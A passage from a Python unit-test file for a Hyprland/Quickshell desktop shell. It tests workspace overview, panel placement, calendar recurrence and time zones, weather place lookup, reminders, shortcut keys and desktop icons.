        self.assertEqual(run_qml(code, "(root.opened = true, root.leaveThen(() => log.push('done')), root.leaveThen(() => log.push('late')), [log, root.opened, typeof root.pending])"), [["wait true", "wait false"], False, "function"])
        source = (REPO / "overlay/services/WorkspaceOverviewState.qml").read_text(encoding="utf-8")
        opening = re.search(r"\n    function open\(.*?\n    \}", source, re.S)[0]
        self.assertLess(opening.index("opened = true"), opening.index("leave.stop()"))
        self.assertLess(opening.index("opened = true"), opening.index("captureSnapshot()"))

    def test_the_windows_while_nothing_follows_them(self):
        code = self.OVERVIEW + "const window = (address, id, rank, more) => Object.assign({address, title: address, workspace: {id, name: String(id)}, wayland: {appId: 'app', fullscreen: false}, lastIpcObject: {focusHistoryID: rank}}, more);" \
            "const Hyprland = {toplevels: {values: [window('a1', 1, 0), window('0xb2', 2, 1, {activated: true}), window('c3', 3, -1, {wayland: {appId: 'tv', fullscreen: true}}), {address: 'd4'}]}};\n" + qml("services/WorkspaceOverviewState.qml", "windowsNow")
        self.assertEqual(run_qml(code, "root.windowsNow().map(w => [w.address, w.class, w.workspace.id, w.fullscreen, w.focusHistoryID])"),
                         [["0xa1", "app", 1, 0, 1], ["0xb2", "app", 2, 0, 0], ["0xc3", "tv", 3, 2, -1]])
        self.assertEqual(run_qml(code, "(GlassTracker.inventoryUsers = 1, GlassTracker.snapshotSerial = 2, root.windowsNow())"), [])

    def test_stage_manager_waits_until_it_is_gone(self):
        self.assertIn("value: WorkspaceOverviewState.opened || WorkspaceOverviewState.leaving", (REPO / "overlay/workspaceoverview/StageManager.qml").read_text(encoding="utf-8"))
        handler = re.search(r"onOverviewChanged: (\{.*?\n    \})", (REPO / "overlay/services/StageManagerState.qml").read_text(encoding="utf-8"), re.S)[1]
        code = "const log = [], cancelStart = () => log.push('cancel'), restore = () => log.push('restore'), overlay = {stop: () => log.push('no overlay')}, settle = {restart: () => log.push('settle')}; let overview = true;"
        self.assertEqual(run_qml(code, f"(() => {{ {handler}; overview = false; {handler}; return log }})()"), ["cancel", "no overlay", "restore", "settle", "cancel", "settle"])


class OnTheDisplayInUse(unittest.TestCase):
    def test_an_open_panel_stays_where_it_is(self):
        for path in ("topbar/menubar/applemenu/AppleMenuWindow", "topbar/statusarea/StatusSubMenuWindow", "topbar/statusarea/controlcenter/ControlGallery",
                     "topbar/statusarea/ai/AiWindow", "switcher/WindowSwitcher", "osd/OSD", "osd/BatteryOSD", "osd/BTBatteryPopup"):
            source = (REPO / f"overlay/ui/{path}.qml").read_text(encoding="utf-8")
            self.assertRegex(source, r"FocusedScreen \{ id: panelScreen; held: \S", path)
            self.assertRegex(source, r"\n +screen: .*panelScreen\.screen\n +onClosed: ", path)
            self.assertNotIn("Hyprland.focusedMonitor", source, path)

    def test_no_looking_for_networks_while_locked(self):
        eligible = re.search(r"readonly property bool eligible: (.*?)\n    \S", (SERVICES / "WifiJoinPolicy.qml").read_text(encoding="utf-8"), re.S)[1]
        code = "const ShellConfig = {ready: true}, SettingsPreferences = {locked: %s}, NetworkManager = {wifiAvailable: true, wifiEnabled: true}, Hotspot = {}, prefs = {notify: true};"
        self.assertEqual([run_qml(code % locked, f"!!({eligible})") for locked in ("false", "true")], [True, False])


class AssignedSpaces(unittest.TestCase):
    """An application that the menu of its Dock icon assigned to a Space."""
    def ask(self, steps):
        code = "let time = 1e6; Date.now = () => time; const log = [], SettingsPreferences = {spaceAssignments: {mail: 2, notes: 'all'}}, Model = {selector: a => 'address:' + a}, WorkspaceOverviewState = {assignmentKey: name => String(name).toLowerCase()};\n" \
            + "const running = {asked: {}}, moveWindow = (address, space) => log.push(address + ' to ' + space), dispatch = text => log.push(text.replace(/\\s/g, '')), assignmentKey = WorkspaceOverviewState.assignmentKey;\n" \
            + "const expect = name => running.expect(name), RunningApps = running; const {asked} = running;\n" \
            + "{ const root = running; " + qml("services/RunningApps.qml", "expect", "expected") + " }\nconst root = {}; " + qml("services/WorkspaceOverviewState.qml", "applyAssignment")
        return run_qml(code, f"(() => {{ {steps}; return log }})()")

    def test_who_opens_it_goes_along(self):
        self.assertEqual(self.ask("expect('Mail'); time += 8000; root.applyAssignment('mail', '0xa', '1')"), ["0xa to 2", 'hl.dsp.focus({window="address:0xa"})'])
        self.assertEqual(self.ask("root.applyAssignment('mail', '0xa', '1')"), ["0xa to 2"], "it opened by itself")
        self.assertEqual(self.ask("expect('Mail'); time += 30000; root.applyAssignment('mail', '0xa', '1')"), ["0xa to 2"], "long ago")
        self.assertEqual(self.ask("expect('Mail'); root.applyAssignment('mail', '0xa', '1'); log.length = 0; root.applyAssignment('mail', '0xb', '1')"), ["0xb to 2"], "only the first window")
        self.assertEqual(self.ask("expect('Mail'); root.applyAssignment('mail', '0xa', '2'); root.applyAssignment('other', '0xa', '1')"), [], "it is there, or has no Space of its own")
        self.assertEqual(self.ask("root.applyAssignment('notes', '0xa', '1')"), [f'hl.dsp.window.{what}({{action="enable",window="address:0xa"}})' for what in ("float", "pin")])


class DoneSound(unittest.TestCase):
    def test_plays_once(self):
        for name in ("Pomodoro", "Timer"):
            source = (REPO / f"overlay/services/{name}State.qml").read_text(encoding="utf-8")
            command = "".join(re.findall(r'"([^"]*)"', re.search(r'"sh", "-c",(.*?)\]', source, re.S)[1]))
            for there, wanted in ((("canberra-gtk-play", "paplay"), ["canberra-gtk-play"]), (("paplay",), ["paplay"]), ((), []), (("broken", "paplay"), ["paplay"])):
                with tempfile.TemporaryDirectory() as folder:
                    for player in there:
                        broken, player = player == "broken", player.replace("broken", "canberra-gtk-play")
                        (Path(folder) / player).write_text("#!/bin/sh\nexit 1\n" if broken else f"#!/bin/sh\necho {player}\n")
                        (Path(folder) / player).chmod(0o755)
                    done = subprocess.run(["/bin/sh", "-c", command], env={"PATH": folder}, capture_output=True, text=True)
                self.assertEqual(done.stdout.split(), wanted, name)


class SyncedCalendar(unittest.TestCase):
    """island-shelf/calendar_store.py"""
    def test_a_task_in_words(self):
        store = load(REPO / "overlay/island-shelf/calendar_store.py", "calendar_store")
        with tempfile.TemporaryDirectory() as folder:
            tasks = store.CalendarStore(folder)
            self.addCleanup(tasks.close)
            said = lambda text: tuple(tasks.natural(text, store.date(2026, 12, 31))[key] for key in ("title", "day"))
            for text, wanted in (("Read tomorrow @Personal", ("Read", "2027-01-01")), ("Leer mañana @Personal", ("Leer", "2027-01-01")),
                                 ("Ler amanhã @Personal", ("Ler", "2027-01-01")), ("Leer hoy", ("Leer", "2026-12-31")),
                                 ("Leer pasado mañana", ("Leer", "2027-01-02")), ("Ler depois de amanhã", ("Ler", "2027-01-02")),
                                 ("Read day after tomorrow", ("Read", "2027-01-02")), ("Mañana leer por la mañana", ("leer por la mañana", "2027-01-01")),
                                 ("Correr por la mañana", ("Correr por la mañana", "2026-12-31")), ("Correr esta mañana", ("Correr esta mañana", "2026-12-31"))):
                self.assertEqual(said(text), wanted, text)
        # The example names a list that there is, whatever a translation calls it.
        code = "const lists = [], root = {};\n" + qml("island-shelf/ShelfCalendar.qml", "example")
        self.assertEqual(run_qml(code, "[root.example('Ler amanhã @Pessoal'), (lists.push({id: 'x', name: 'Work $&'}), root.example('a @b')), (lists.push({id: 'personal', name: 'Me'}), root.example('a @b'))]"),
                         ["Ler amanhã @Personal", "a @Work $&", "a @Me"])

    def test_times_other_calendars_understand(self):
        store = load(REPO / "overlay/island-shelf/calendar_store.py", "calendar_store")
        event, put = {"DURATION": 1}, {}
        component = type("Component", (dict,), {"add": lambda self, key, value: put.__setitem__(key, value)})(event)
        zone = os.environ.get("TZ")
        self.addCleanup(lambda: (os.environ.__setitem__("TZ", zone) if zone else os.environ.pop("TZ", None), time.tzset()))
        for tz, hour in (("Europe/Madrid", 8), ("America/Sao_Paulo", 13)):
            os.environ["TZ"] = tz
            time.tzset()
            store.set_event_dates(component, {"day": "2027-07-10", "time": "10:00", "endTime": "11:30"})
            self.assertEqual([put[key].strftime("%H:%M %Z") for key in ("DTSTART", "DTEND")], [f"{hour:02}:00 UTC", f"{hour + 1:02}:30 UTC"])
        store.set_event_dates(component, {"day": "2027-07-10", "allDay": True})
        self.assertEqual([str(put[key]) for key in ("DTSTART", "DTEND")], ["2027-07-10", "2027-07-11"])

    def test_the_end_of_a_length(self):
        store = load(REPO / "overlay/island-shelf/calendar_store.py", "calendar_store")
        zone, D, delta = zoneinfo.ZoneInfo("Europe/Madrid"), store.datetime, store.timedelta

        def end(start, length):
            def decoded(*_):
                if isinstance(length, Exception):
                    raise length
                return length
            return store.after(start, type("Event", (), {"decoded": decoded}))
        night = D(2027, 3, 28, 1, tzinfo=zone)  # the clock goes from 2 to 3
        self.assertEqual(end(night, delta(hours=2)).astimezone(zone).hour, 4)
        self.assertEqual(end(night, delta(days=1)).astimezone(zone).replace(tzinfo=None), D(2027, 3, 29, 1))
        for unreadable in (ValueError("x"), None):
            self.assertEqual(end(night, unreadable), night)
            self.assertEqual(end(store.date(2027, 7, 10), unreadable), store.date(2027, 7, 11))
        self.assertEqual(end(store.date(2027, 7, 10), delta(days=3)), store.date(2027, 7, 13))

    @unittest.skipUnless(importlib.util.find_spec("icalendar"), "needs icalendar")
    def test_an_event_with_a_duration(self):
        with tempfile.TemporaryDirectory() as folder:
            store = load(REPO / "overlay/island-shelf/calendar_store.py", "calendar_store")
            (Path(folder) / "a.ics").write_text("BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:x\r\nBEGIN:VEVENT\r\nUID:1\r\nSUMMARY:x\r\nDTSTART:20270710T100000Z\r\nDURATION:PT1H30M\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n")
            row = store.synced_items({"p": Path(folder)})[0]
        minutes = lambda text: int(text[:2]) * 60 + int(text[3:])
        self.assertEqual((minutes(row["end_time"]) - minutes(row["time"])) % 1440, 90)

    def synced(self, *parts, tz="UTC"):
        """A synced calendar with these parts in one file."""
        zone = os.environ.get("TZ")
        self.addCleanup(lambda: (os.environ.__setitem__("TZ", zone) if zone else os.environ.pop("TZ", None), time.tzset()))
        os.environ["TZ"] = tz
        time.tzset()
        store = load(REPO / "overlay/island-shelf/calendar_store.py", "calendar_store")
        folder = Path(tempfile.mkdtemp()).resolve()
        self.addCleanup(shutil.rmtree, folder, True)
        lines = ["BEGIN:VCALENDAR", "VERSION:2.0", "PRODID:x", *(line for part in parts for line in part.strip().split("\n")), "END:VCALENDAR", ""]
        (folder / "a.ics").write_text("\r\n".join(line.strip() for line in lines))
        pairs = {"p": folder}
        store.calendar_sync_pairs = lambda: pairs
        return store, folder / "a.ics", lambda: store.synced_items(pairs)

    @staticmethod
    def today(tz):
        """Not date.today(): this computer may have another day than the place of the test."""
        from datetime import datetime
        from zoneinfo import ZoneInfo
        return datetime.now(ZoneInfo(tz)).date()

    @unittest.skipUnless(importlib.util.find_spec("icalendar"), "needs icalendar")
    def test_events_that_repeat_are_shown(self):
        from datetime import timedelta
        today = self.today("Europe/Madrid")
        day = lambda n: today + timedelta(days=n)
        code = lambda n: day(n).strftime("%Y%m%d")
        store, _, rows = self.synced(f"""BEGIN:VEVENT
            UID:1
            SUMMARY:stand-up
            DTSTART;TZID=Europe/Madrid:{code(0)}T100000
            DTEND;TZID=Europe/Madrid:{code(0)}T103000
            RRULE:FREQ=DAILY;COUNT=5
            EXDATE;TZID=Europe/Madrid:{code(1)}T100000
            END:VEVENT
            BEGIN:VEVENT
            UID:1
            SUMMARY:moved
            RECURRENCE-ID;TZID=Europe/Madrid:{code(2)}T100000
            DTSTART;TZID=Europe/Madrid:{code(9)}T120000
            DTEND;TZID=Europe/Madrid:{code(9)}T123000
            END:VEVENT
            BEGIN:VEVENT
            UID:2
            SUMMARY:birthday
            DTSTART;VALUE=DATE:19900228
            RRULE:FREQ=YEARLY
            END:VEVENT
            BEGIN:VEVENT
            UID:3
            SUMMARY:over
            DTSTART:20200101T100000Z
            RRULE:FREQ=DAILY;UNTIL=20200301T100000Z
            END:VEVENT""", tz="Europe/Madrid")
        found = rows()
        self.assertEqual([(row["title"], row["day"], row["time"], row["end_time"]) for row in found if row["uid"] == "1"],
                         [("stand-up", str(day(n)), "10:00", "10:30") for n in (0, 3, 4)] + [("moved", str(day(9)), "12:00", "12:30")])
        self.assertTrue(all(row["all_day"] and row["day"].endswith("02-28") and row["end_day"] == row["day"] for row in found if row["uid"] == "2"))
        self.assertIn(sum(row["uid"] == "2" for row in found), (1, 2))
        self.assertFalse([row for row in found if row["uid"] == "3"])
        # Without an id the island opens no editor for them.
        self.assertEqual({row["id"] for row in found}, {""})
        self.assertEqual({row["list_id"] for row in found}, {next(iter(store.synced_calendar_lists({"p": _.parent}).values()))["id"]})

    @unittest.skipUnless(importlib.util.find_spec("icalendar"), "needs icalendar")
    def test_odd_rules_cost_only_themselves(self):
        from datetime import date, timedelta
        today = self.today("America/New_York")
        code = lambda n: (today + timedelta(days=n)).strftime("%Y%m%d")
        event = lambda uid, *lines: "\n".join(["BEGIN:VEVENT", f"UID:{uid}", *lines, "END:VEVENT"])
        start = f"DTSTART:{code(0)}T100000"
        store, _, rows = self.synced(event("stuck", start, "RRULE:FREQ=DAILY;INTERVAL=0"), event("never", start, "RRULE:FREQ=DAILY;BYMONTH=2;BYMONTHDAY=30"),
                                 event("hourly", start, "RRULE:FREQ=HOURLY"), event("unknown", start, "RRULE:RSCALE=HEBREW;FREQ=DAILY"),
                                 event("floating", start, "DURATION:PT1H", "RRULE:FREQ=DAILY;COUNT=3"), event("floating", f"RECURRENCE-ID:{code(1)}T100000", "STATUS:CANCELLED"),
                                 event("guest", f"RECURRENCE-ID:{code(5)}T100000", f"DTSTART:{code(5)}T100000", "DURATION:PT1H"),
                                 event("spans", start, "DURATION:PT1H", f"RDATE;VALUE=PERIOD:{code(3)}T100000/PT3H"),
                                 *(event(f"many{n}", start, "DESCRIPTION:" + "x" * 900, "RRULE:FREQ=DAILY") for n in range(20)), tz="America/New_York")
        began = time.monotonic()
        found = rows()
        self.assertLess(time.monotonic() - began, 20)
        shown = lambda uid: [(row["day"], row["time"], row["end_time"]) for row in found if row["uid"] == uid]
        day = lambda n: str(today + timedelta(days=n))
        self.assertEqual(shown("floating"), [(day(0), "10:00", "11:00"), (day(2), "10:00", "11:00")])
        self.assertEqual(shown("guest"), [(day(5), "10:00", "11:00")])
        self.assertEqual(shown("spans"), [(day(0), "10:00", "11:00"), (day(3), "10:00", "13:00")])
        self.assertFalse({"stuck", "hourly"} & {row["uid"] for row in found}, "khal shows those")
        near = store.nearest(found)
        self.assertEqual(sum(not row["id"] for row in near), 2000)
        self.assertLess(max(abs((date.fromisoformat(row["day"]) - today).days) for row in near), 101)
        self.assertLess(len(json.dumps(near)), 1_000_000)

    @unittest.skipUnless(importlib.util.find_spec("icalendar"), "needs icalendar")
    def test_ten_o_clock_stays_ten_o_clock(self):
        import icalendar
        store = load(REPO / "overlay/island-shelf/calendar_store.py", "calendar_store")
        event = icalendar.Calendar.from_ical("BEGIN:VCALENDAR\r\nBEGIN:VEVENT\r\nUID:1\r\nDTSTART;TZID=Europe/Madrid:20270320T100000\r\nDURATION:PT1H\r\nRRULE:FREQ=WEEKLY;UNTIL=20270403T080000Z\r\nEND:VEVENT\r\nEND:VCALENDAR\r\n").walk("VEVENT")
        days = store.occurrences(event, store.date(2027, 3, 1), store.date(2027, 5, 1))
        self.assertEqual([start.astimezone(store.timezone.utc).strftime("%m-%d %H") for _, start, _ in days], ["03-20 09", "03-27 09", "04-03 08"])

    @unittest.skipUnless(importlib.util.find_spec("icalendar"), "needs icalendar")
    def test_a_task_keeps_its_day(self):
        # 01:00 UTC on the 11th is the evening of the 10th in São Paulo.
        store, path, rows = self.synced("BEGIN:VTODO\nUID:1\nSUMMARY:a\nDUE:20270711T010000Z\nEND:VTODO", "BEGIN:VTODO\nUID:2\nSUMMARY:b\nEND:VTODO",
                                        "BEGIN:VTODO\nUID:3\nSUMMARY:done\nSTATUS:COMPLETED\nEND:VTODO",
                                        "BEGIN:VTODO\nUID:4\nSUMMARY:weekly\nDUE:20270710\nRRULE:FREQ=WEEKLY\nEND:VTODO", tz="America/Sao_Paulo")

        def change(uid, **values):
            row = next(row for row in rows() if row["uid"] == uid)
            store.update_synced_item(dict(dict(operation="save", id=row["id"], revision=row["revision"], title="new", day=row["day"]), **values))
            return next((line for line in next(part for part in path.read_text().split("BEGIN:VTODO") if f"UID:{uid}" in part).splitlines() if line.startswith("DUE")), "")
        self.assertEqual([(row["uid"], row["day"] if row["uid"] == "1" else "", row.get("undated", False)) for row in rows()],
                         [("1", "2027-07-10", False), ("2", "", True), ("4", "", False)])
        self.assertEqual(change("1"), "DUE:20270711T010000Z")
        self.assertEqual(change("1", day="2027-07-20"), "DUE:20270721T010000Z")
        self.assertEqual(change("2", day=""), "")
        self.assertIn(store.date.today().strftime("%Y%m%d"), change("2", day=str(store.date.today())), "today is a date too")
        self.assertIn("20270801", change("2", day="2027-08-01"))
        self.assertEqual([row["uid"] for row in rows() if row.get("repeats")], ["4"])
        with self.assertRaises(ValueError):
            change("4", operation="complete", completed=True)

    @unittest.skipUnless(importlib.util.find_spec("icalendar"), "needs icalendar")
    def test_a_whole_day_that_ends_on_itself(self):
        rows = self.synced("BEGIN:VEVENT\nUID:1\nDTSTART;VALUE=DATE:20270710\nDTEND;VALUE=DATE:20270710\nEND:VEVENT")[2]()
        self.assertEqual((rows[0]["day"], rows[0]["end_day"]), ("2027-07-10", "2027-07-10"))


class SmallFixes(unittest.TestCase):
    def test_the_quote_changes_at_midnight_in_summer(self):
        code = "const RealDate = Date, root = {}; let now; Date = function (...a) { return a.length ? new RealDate(...a) : new RealDate(now) };\n" + qml("services/QuoteState.qml", "_dayOfYear")
        self.assertEqual(run_qml(code, "(() => [[0, 1, 12], [6, 10, 0], [6, 10, 23]].map(([m, d, h]) => { now = new RealDate(2027, m, d, h, 30); return root._dayOfYear() }))()"), [1, 191, 191])

    def test_an_old_error_is_no_refusal(self):
        source = (REPO / "overlay/settingsapp/SettingsRow.qml").read_text(encoding="utf-8")
        send = re.search(r"function send\(\){.*?restore\(\)}", source)[0]
        code = "const log = [], text = 'name'; let refuse = false; const root = {settingsState: {error: 'old'}, edited(t) { if (refuse) this.settingsState.error = 'no'; log.push(t) }}, restore = () => log.push('back');\n" + send
        self.assertEqual(run_qml(code, "(() => { send(); refuse = true; send(); root.settingsState = null; root.edited = t => log.push(t); send(); return log })()"), ["name", "name", "back", "name"])
        self.assertEqual(re.findall(r"(?<!: naming )SettingsState\b.*", source), ["SettingsState:null"], "the shell must not start the service of Settings")

    def test_caps_lock_waits_for_its_lights(self):
        source = (REPO / "overlay/rosa/services/Keyboard.qml").read_text(encoding="utf-8")
        self.assertIn("root.capsLeds = found; ledsRead.restart()", source)
        self.assertRegex(source, r"id: ledsRead; interval: 400; onTriggered: root.updateCaps\(\)")


    def test_the_best_emoji_first(self):
        code = "const I18n = {lang: 'en'}, aliases = {'d': 'thumbs up'}, root = {tone: 0, category: 0}; let filtered, category = 0, recent = []; const row = (emoji, name) => ({emoji, name, pt: name, search: name, tones: {}});\n"
        code += "const items = [row('a', 'star-struck'), row('b', 'mustard'), row('c', 'glowing star'), row('e', 'starfish'), row('f', 'star')];\n"
        body = qml("services/EmojiState.qml", "normalize", "label", "rank", "refresh")
        code += "let query = 'star';\n" + body + "\nconst {normalize, label, rank} = root;"
        code = code.replace("const items = ", "let selected = 0; const items = ")
        self.assertEqual(run_qml(code, "(() => { root.refresh(); return filtered.map(item => item.emoji) })()"), ["f", "a", "c", "e", "b"])


class BatteryUsage(unittest.TestCase):
    def series(self, entries, daily=False):
        now = 1767100000000
        rows = [{"timestamp": now / 1000 - ago * 60, "percent": percent, "state": state, "screenOn": on} for ago, percent, state, on in entries]
        return js("BatteryBuckets.js", f"(() => {{ const s = series({json.dumps(rows)}, {now}, {json.dumps(daily)}); return [s.available, s.screen.reduce((a, b) => a + b.value, 0), s.charge.reduce((a, b) => a + b.value, 0)] }})()",
                  folder=REPO / "overlay/ui/settings/pages")

    def test_only_time_that_passed_counts(self):
        # Several samples in one minute, as after some logins, are not ten minutes each.
        self.assertEqual(self.series([(30, 50, "discharging", True), (29, 50, "discharging", True), (28, 50, "discharging", True)])[:2], [True, 12])
        # Nor is a night with the lid closed.
        self.assertEqual(self.series([(700, 50, "discharging", True), (20, 48, "discharging", True)])[1], 20)
        self.assertEqual(self.series([(20, 50, "discharging", False)])[1], 0)
        self.assertEqual(self.series([])[0], False)


class WeatherPlaces(unittest.TestCase):
    PLACES = [("Los Angeles", "US", "California", 3800000), ("Los Angeles", "CL", "Bío Bío", 125000), ("Toronto", "CA", "Ontario", 2700000), ("Toronto", "US", "Ohio", 5000),
              ("Springfield", "US", "Missouri", 160000), ("Springfield", "US", "Illinois", 114000), ("Georgetown", "GY", "Demerara", 235000), ("London", "GB", "England", 8900000),
              ("Cologne", "DE", "North Rhine-Westphalia", 1080000), ("Dover", "US", "Delaware", 38000), ("Dover", "GB", "England", 31000)]

    def found(self, *texts):
        rows = [dict(name=name, country_code=code, country={"GY": "Guyana"}.get(code, ""), admin1=region, population=people) for name, code, region, people in self.PLACES]
        return js("WeatherPlace.js", f"{json.dumps(texts)}.map(t => {{ const p = pick({json.dumps(rows)}, parse(t)); return p && p.country_code + ' ' + p.admin1 }})")

    def test_states_and_countries(self):
        self.assertEqual(self.found("Los Angeles, CA", "Toronto, CA", "Springfield, IL", "London, UK", "London, United Kingdom", "Georgetown, Guyana", "Los Angeles, Chile", "Springfield, Peru", "Dover, DE"),
                         ["US California", "CA Ontario", "US Illinois", "GB England", "GB England", "GY Demerara", "CL Bío Bío", None, "US Delaware"])
        self.PLACES = [("Madrid", "ES", "Madrid", 3200000), ("Vitória", "BR", "Espírito Santo", 300000), ("Vitoria", "ES", "Basque Country", 250000), ("Salem", "US", "South Carolina", 4000),
                       ("Stockholm", "SE", "Stockholm", 1500000), ("Casablanca", "MA", "Casablanca-Settat", 3100000), ("Boston", "US", "Massachusetts", 650000), ("Recife", "BR", "Pernambuco", 1600000),
                       ("Lima", "PE", "Lima", 7700000), ("Santos", "BR", "São Paulo", 430000), ("Cologne", "DE", "North Rhine-Westphalia", 1080000)]
        self.assertEqual(self.found("Madrid, ES", "Vitória, ES", "Salem, SC", "Stockholm, SE", "Casablanca, MA", "Boston, MA", "Recife, PE", "Lima, PE", "Santos, SP", "Madrid, MG"),
                         ["ES Madrid", "BR Espírito Santo", "US South Carolina", "SE Stockholm", "MA Casablanca-Settat", "US Massachusetts", "BR Pernambuco", "PE Lima", "BR São Paulo", None])
        self.PLACES = [row for row in self.PLACES if row[0] == "Cologne"]
        self.assertEqual(self.found("Köln, DE", "Köln, Alemania"), ["DE North Rhine-Westphalia"] * 2)

    def test_what_the_service_is_asked(self):
        urls = js("WeatherPlace.js", "['Madrid, Spain', 'Salem, SC', 'München'].map(t => search(parse(t)))")
        self.assertEqual([url.split("?name=")[1] for url in urls], ["Madrid&count=20&language=en&countryCode=ES", "Salem&count=100&language=en", "M%C3%BCnchen&count=20&language=en"])

    def test_settings_tells_which_place_it_is(self):
        place = (REPO / "overlay/services/WeatherPlace.js").read_text(encoding="utf-8").replace(".pragma library", "")
        code = f"const WeatherPlace = (() => {{ {place}\nreturn {{parse, pick, search}} }})();" + """
const asked = [], kept = [], I18n = {tr: text => text}, root = {place: '', asked: 0}, Rosa = {Prefs: {set(key, value) { kept.push(value); root.place = value }}};
function XMLHttpRequest() { this.open = () => {}; this.send = () => asked.push(this) }
XMLHttpRequest.DONE = 4;
const answer = (request, ...results) => { Object.assign(request, {readyState: 4, status: 200, responseText: JSON.stringify({results})}); request.onreadystatechange() };
""" + qml("settingsapp/WeatherPage.qml", "choose")
        self.assertEqual(run_qml(code, """(() => { root.choose('Madrit'); answer(asked[0]); const wrong = [root.wrong, root.verdict];
  root.choose('Madrid, Spain'); const waiting = root.verdict; root.choose('Porto'); answer(asked[2], {name: 'Porto', admin1: 'Porto', country: 'Portugal', country_code: 'PT'});
  const right = root.verdict; answer(asked[1]); const late = [root.wrong, root.verdict]; root.choose('40.4,-3.7'); root.choose('40.4,-3.7');
  return [wrong, waiting, right, late, root.verdict, asked.length, kept] })()"""),
                         [[True, "No place with this name was found."], "", "Porto, Portugal", [False, "Porto, Portugal"], "", 3, ["Madrit", "Madrid, Spain", "Porto", "40.4,-3.7"]])


class Wakeups(unittest.TestCase):
    def test_reminders_wake_the_shell_only_when_there_is_something(self):
        code = "let now = 1e9; const Date = {now: () => now}, root = {now: 0};\n" + qml("rosa/services/Reminders.qml", "untilNext")
        waits = [([], 30000), ([30 * 86400000], 30000), ([5000], 5000), ([3600000 + 2000], 2000), ([100], 250), ([-60000], 30000), ([86400000, 9000], 9000)]
        calls = ",".join(f"(root.pending = {json.dumps(left)}.map(t => ({{at: now + t}})), root.untilNext())" for left, _ in waits)
        self.assertEqual(run_qml(code, f"[{calls}]"), [wait for _, wait in waits])


    def test_a_new_reminder_is_near_at_once(self):
        code = "let clock = 1e9, saved = 0; const Date = {now: () => clock}, root = {now: 0, seq: 1, items: [], persist: () => saved++, parse: t => ({title: t, at: clock + 60000})};\n"
        code += qml("rosa/services/Reminders.qml", "add", "toggle", "snooze")
        steps = ",".join(f"(clock += 5000, {step}, root.now === clock)" for step in ("root.add('Tea')", "root.toggle(1)", "root.snooze(1, 5)"))
        self.assertEqual(run_qml(code, f"[{steps}]"), [True] * 3)

    def test_a_process_that_follows_a_setting_keeps_following(self):
        # `x.running = true` ends the binding of `running: setting`: turning the setting off no longer stops x.
        for path in sorted((REPO / "overlay").rglob("*.qml")):
            source = path.read_text(encoding="utf-8")
            for process in re.finditer(r"\bProcess\s*{([^{}]*)", source):
                name, bound = re.search(r"\bid:\s*(\w+)", process[1]), re.search(r"\brunning:\s*([^;\n]+)", process[1])
                if name and bound and bound[1].strip() not in ("true", "false") and "Quickshell.env" not in bound[1]:
                    self.assertNotRegex(source, rf"\b{name[1]}\.running\s*=\s*(?:true|false)\b", path)


class ShortcutKeys(unittest.TestCase):
    """settingsapp/ShortcutRecorder.qml: what a key press is called."""

    def chord(self, key, place, *modifiers):
        source = (REPO / "overlay/settingsapp/ShortcutRecorder.qml").read_text(encoding="utf-8")
        body = source[source.index("Keys.onPressed: event => {") + 26:source.index("Keys.onReleased")].rstrip()[:-1]
        numbers = {name: 0x1000000 + at for at, name in enumerate(sorted(set(re.findall(r"Qt\.(Key_\w+)", source))))}
        numbers.update(Key_F1=0x1000100, Key_F35=0x1000122, Key_Asterisk=0x2a, Key_Plus=0x2b, Key_Slash=0x2f, MetaModifier=1, ControlModifier=2, AltModifier=4, ShiftModifier=8, KeypadModifier=16)
        press = {"key": numbers.get(key, key), "nativeScanCode": place, "modifiers": sum(numbers[m + "Modifier"] for m in modifiers)}
        code = f"const Qt = {json.dumps(numbers)}, root = {{recording: true, pendingChord: ''}}, inhibitor = {{active: true}};\nconst press = event => {{{body}}};\npress({json.dumps(press)});"
        return run_qml(code, "root.pendingChord")

    def test_numbers_with_shift(self):
        self.assertEqual(self.chord("Key_Asterisk", 17, "Meta", "Shift"), "Super+Shift+8")
        self.assertEqual(self.chord(0x40, 11, "Meta", "Shift"), "Super+Shift+2")
        self.assertEqual(self.chord("Key_Slash", 16, "Meta", "Shift"), "Super+Shift+7")
        self.assertEqual(self.chord("Key_Slash", 61, "Meta"), "Super+slash")
        self.assertEqual(self.chord(0xc9, 11, "Meta"), "Super+2")
        self.assertEqual(self.chord(0xd1, 47, "Meta"), "Super+code:47")
        self.assertEqual(self.chord("Key_Asterisk", 63, "Meta", "Keypad"), "Super+KP_Multiply")


class DesktopIcons(unittest.TestCase):
    def test_a_renamed_file_keeps_its_place(self):
        code = "const root = {};\n" + qml("services/WidgetState.qml", "renameIcon")
        places = [{"name": "report", "col": 7, "row": 5}, {"name": "draft", "col": 0, "row": 0}]
        ask = lambda old, new: f"(root.iconPositions = {json.dumps(places)}, root.renameIcon('{old}', '{new}'), root.iconPositions)"
        self.assertEqual(run_qml(code, ask("draft", "report")), [{"name": "report", "col": 0, "row": 0}])
        self.assertEqual(run_qml(code, ask("draft", "draft")), places)
        self.assertEqual(run_qml(code, ask("new", "report")), places)

    def test_hidden_icons_are_out_of_reach(self):
        # Stage Manager hides them too: only WidgetState itself may look at the setting alone.
        for path in ("ui/desktop/DesktopIconGrid.qml", "ui/desktop/DesktopLayer.qml", "components/glass/DesktopSnapshot.qml"):
            self.assertNotIn("showDesktopIcons", (REPO / "overlay" / path).read_text(encoding="utf-8"), path)

    def test_spotlight_brings_an_app_forward_once(self):
        code = """const asked = [], WorkspaceOverviewState = {opened: false}, Hyprland = {usingLua: true, focusedWorkspace: {id: 1}, dispatch: text => asked.push(text)};
            const root = {}, raising = {entry: null, panels: 0, special: false, stop: () => {}}, bring = entry => asked.push('worker'), bringNow = () => root.bringNow(),
                nearest = entry => entry.instances.slice().sort((a, b) => a.focusOrder - b.focusOrder);
            const app = ws => ({instances: [{address: '0xb', ws: ws, focusOrder: 2}, {address: '0xa', ws: ws, focusOrder: 1}]});
        """ + qml("tahoedock/TahoeDockSurface.qml", "panelEvent", "bringNow")
        panel = "root.panelEvent('openlayer', 'quickshell:spotlight'), raising.entry = app(%s), root.panelEvent('closelayer', 'quickshell:dock'), asked.push('gone'), root.panelEvent('closelayer', 'quickshell:spotlight'), root.panelEvent('closelayer', 'quickshell:spotlight')"
        # The focus alone leaves a window behind those that cover it.
        front = ['hl.dsp.focus({window="address:0xa"})', 'hl.dsp.window.alter_zorder({mode="top",window="address:0xa"})']
        self.assertEqual(run_qml(code, f"({panel % 1}, asked)"), ["gone", *front])
        self.assertEqual(run_qml(code, f"({panel % 2}, asked)"), ["gone", "worker"], "on another Space")
